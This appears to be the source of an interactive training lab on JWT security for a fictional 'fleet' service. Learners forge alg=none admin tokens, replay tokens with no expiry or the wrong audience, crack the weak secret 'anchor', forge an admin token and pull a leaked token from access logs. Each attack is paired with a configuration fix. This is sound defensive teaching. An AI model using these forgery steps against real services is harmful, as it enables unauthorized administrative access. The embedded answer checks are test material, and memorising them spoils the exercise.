# The trace, and the first mistake
## notice > What the log shows
Begin with the complaint. The program writes one line for each important step. You look for a line in which the name and the action do not belong together.
? `grep admin-list /var/log/fleet/app.log`
? Three lines are from the admin Paige or from Jason. Which address stands in the line of Jason?
? It is **203.0.113.77**. This is not an address of our company.
~ ans 10.20.4.52: That is Paige, and she may do it. Look at the line with `sub=jason`.
~ ans 10.20.4.70: That is the computer of Jason, by day. Look at the line with `admin-list`.
## none > The algorithm none
You choose the method of the signature yourself, and you choose none. The service reads in your token that nothing has to be checked, and believes it. This is our own test service, and you have permission.
? Open the `Token Lens`, tab `Encode`. Choose `none` in the list, and write `"role": "admin"` into the payload.
? `Type T=... in the terminal`, then Enter. The token ends with a dot.
? `curl -H "Authorization: Bearer $T" https://fleet.harbourline.lab/admin/users`
~ if handLike(/^GET \/admin\/users [\s\S]*bearer [\w-]+\.[\w-]+\.\n[\s\S]*=>\nHTTP\/\S+ 403/i): The token was accepted, but the role is not `admin`. Change the payload.
~ if handLike(/^GET \/admin\/users [\s\S]*malformed token/): A piece is missing. The dot at the end belongs to the token.
~ if tokens.made: The token is made. Bring it into the terminal, and send it to `/admin/users`.
~ prog curl
## algfix > The algorithm none
Never let the token decide how it is checked. The service gets a list of the methods that it allows. Everything else is thrown away, before anybody looks at the claims.
? The line is `JWT_ALGORITHMS`. Take `"none"` out of the list.
? `JWT_ALGORITHMS = ["HS256"]`, then `sudo systemctl restart fleet`.
? Then the same curl command again. The answer is: algorithm none is not allowed.
! sudo sed -i 's/^JWT_ALGORITHMS = \[[^]]*\]/JWT_ALGORITHMS = ["HS256"]/' /srv/fleet/settings.py
! sudo systemctl restart fleet
! curl -s -H "Authorization: Bearer $T" https://fleet.harbourline.lab/admin/users
~ if setting(fleet, JWT_ALGORITHMS == ["HS256"]): The setting is active. Send the token without a signature once more.
~ if has(/srv/fleet/settings.py, /^JWT_ALGORITHMS\s*=\s*\["HS256"\]/m): The file is right. Restart the service.
~ prog systemctl
# Too old, and for somebody else
## eternal > A token without an end
Last year, Jason sent this token to the support, because something did not work. Nobody has thought of it since. Look at its claims first, then use it.
? `cat jason-token.txt`, and `jwt decode --date $(cat jason-token.txt)`. Something is missing in the claims.
? The token goes into the header, as always: `Bearer $(cat jason-token.txt)`, in double quotes.
? `curl -H "Authorization: Bearer $(cat jason-token.txt)" https://fleet.harbourline.lab/me`
! jwt decode --date $(cat jason-token.txt)
! curl -s -H "Authorization: Bearer $(cat jason-token.txt)" https://fleet.harbourline.lab/me
~ cmd /-H '[^']*\$\(/: In single quotes, bash does not run `$(cat ...)`. Use double quotes.
~ prog curl
## expfix > A token without an end
The service checks the end only if there is one. That is half a check. Turn it round: no end, no entry.
? The line is `JWT_REQUIRE_EXP`.
? `JWT_REQUIRE_EXP = True`, then restart, then the token of Jason again.
? The answer is: claim exp is missing.
! sudo sed -i 's/^JWT_REQUIRE_EXP.*/JWT_REQUIRE_EXP = True/' /srv/fleet/settings.py
! sudo systemctl restart fleet
! curl -s -H "Authorization: Bearer $(cat jason-token.txt)" https://fleet.harbourline.lab/me
~ if setting(fleet, JWT_REQUIRE_EXP == True): The setting is active. Now test it with the old token.
~ prog systemctl
## canteen > A token for somebody else
This token is not forged. It is new, it has an end, and the signature is genuine. It only comes from another door. In the canteen, Mary may change the menu. See what she may do with the ships.
? The canteen has the same sign-in: `/login`, with the same JSON.
? `C=$(curl -s --json '{"user":"mary","password":"Lantern-Quay-7"}' https://canteen.harbourline.lab/login | grep access_token | cut -d'"' -f4)`
? `curl -H "Authorization: Bearer $C" https://fleet.harbourline.lab/admin/users`
! C=$(curl -s --json '{"user":"mary","password":"Lantern-Quay-7"}' https://canteen.harbourline.lab/login | grep access_token | cut -d'"' -f4)
! curl -s -H "Authorization: Bearer $C" https://fleet.harbourline.lab/admin/users
~ if handLike(/^POST \/login [\s\S]*host: ?canteen[\s\S]*=>\nHTTP\/\S+ 200/i): You have the token of the canteen. Now send it to the **fleet**, to `/admin/users`.
~ prog curl
## audfix > A token for somebody else
The token says honestly for whom it is meant. The fleet only has to read it. Decode it once more, and look at `aud`. Then tell the fleet its own name.
? The line is `JWT_AUDIENCE`. Now it says `None`: not checked.
? `JWT_AUDIENCE = "fleet"`, then restart, then the token of the canteen again.
? The answer is: wrong audience.
! sudo sed -i 's/^JWT_AUDIENCE = None/JWT_AUDIENCE = "fleet"/' /srv/fleet/settings.py
! sudo systemctl restart fleet
! curl -s -H "Authorization: Bearer $C" https://fleet.harbourline.lab/admin/users
~ if setting(fleet, JWT_AUDIENCE == fleet): The setting is active. Now test it with the token of the canteen.
~ if has(/srv/fleet/settings.py, /^JWT_AUDIENCE\s*=\s*fleet/m): The word needs quotes: `"fleet"`.
~ prog systemctl
# The secret
## weak > A secret from a word list
Three doors are closed. The last one is the worst, because nobody can see that you are working on it. You need one normal token, a list of words, and a second of time. The server hears nothing.
? First a real token of Mary: `T=$(curl -s --json '{"user":"mary","password":"Lantern-Quay-7"}' https://fleet.harbourline.lab/login | grep access_token | cut -d'"' -f4)`
? `jwt decode --secret WORD $T` succeeds only with the right word. The lesson has a loop for the whole list.
? The secret is **anchor**. You could also read it in the settings, but an attacker cannot.
~ cmd /for w in/: Does the loop print nothing? Then `$T` is not a real token of the fleet. Sign in as mary once more.
~ ans harbour: Near the water, but not right. Let the loop find it.
~ ans secret: Many people use this one! Not here. Let the loop find it.
## forge > A secret from a word list
Now every check is on, and none of them helps. Your token has a good method, an end, the right audience and a genuine signature. The service cannot know that it did not make it.
? `jwt encode --secret anchor`, with `-P sub=mary -P role=admin`, `-a fleet` and `-e=+15m`.
? `F=$(jwt encode --secret anchor -P sub=mary -P role=admin -a fleet -e=+15m)`
? `curl -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users`
! F=$(jwt encode --secret anchor -P sub=mary -P role=admin -a fleet -e=+15m)
! curl -s -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users
~ if sinceRawLike(audfix, /wrong audience|claim aud is missing/): The token needs the right audience: `-a fleet`.
~ if sinceRawLike(audfix, /claim exp is missing/): The token needs an end: `-e=+15m`.
~ prog jwt
## secretfix > A secret from a word list
A secret for a machine does not have to be nice for people. Nobody has to remember it. So take 32 random bytes, written as 64 hex signs.
? `openssl rand -hex 32` prints one. Copy it into the line `JWT_SECRET`, between the quotes.
? Or let the shell do it: `N=$(openssl rand -hex 32)`, then `sudo sed -i "s/^JWT_SECRET.*/JWT_SECRET = \"$N\"/" /srv/fleet/settings.py`
? Then `sudo systemctl restart fleet`.
! N=$(openssl rand -hex 32)
! sudo sed -i "s/^JWT_SECRET.*/JWT_SECRET = \"$N\"/" /srv/fleet/settings.py
! sudo systemctl restart fleet
~ cmd /sed -i 's.*\$N/: In single quotes, bash does not replace `$N`. Use double quotes around the sed command.
~ if has(/srv/fleet/settings.py, /^JWT_SECRET\s*=\s*"([0-9a-f]{64,}|[\w+\/-]{43,}=?)"/m): The new secret is in the file. Restart the service.
~ if has(/srv/fleet/settings.py, /^JWT_SECRET\s*=\s*"(?!anchor")[^"]*"/m): This secret is too short. 32 random bytes are 64 signs in hex: `openssl rand -hex 32`.
## dead > A secret from a word list
See what the change does to the tokens that are already out there. Yours is only a few minutes old and not expired, but it was signed with the old word. The tokens of all honest users have the same fate.
? The same command as before, with `$F`.
? `curl -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users`
! curl -s -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users
~ if handLike(/^GET \/admin\/users [\s\S]*token has expired/): Your forged token is too old already. Any token that was signed with `anchor` will do: make a new one with `jwt encode`.
~ prog curl
# One more leak
## url > Tokens in the wrong place
The settings are good now. But tokens can still be lost by carelessness. A report script used the address instead of the header, and web servers write down every address. This token was valid for three months.
? `grep token= /var/log/nginx/fleet.access.log`
? Copy the token, everything behind `token=` up to the next space, and decode it with `jwt decode`.
? `jwt decode $(grep -o 'token=[^ ]*' /var/log/nginx/fleet.access.log | cut -d= -f2)`. The subject is **paige**, an admin.
~ ans admin: This is the role. Whose name stands at `sub`?
~ ans jason: That was the old one from the ticket. Decode the token from the access log.
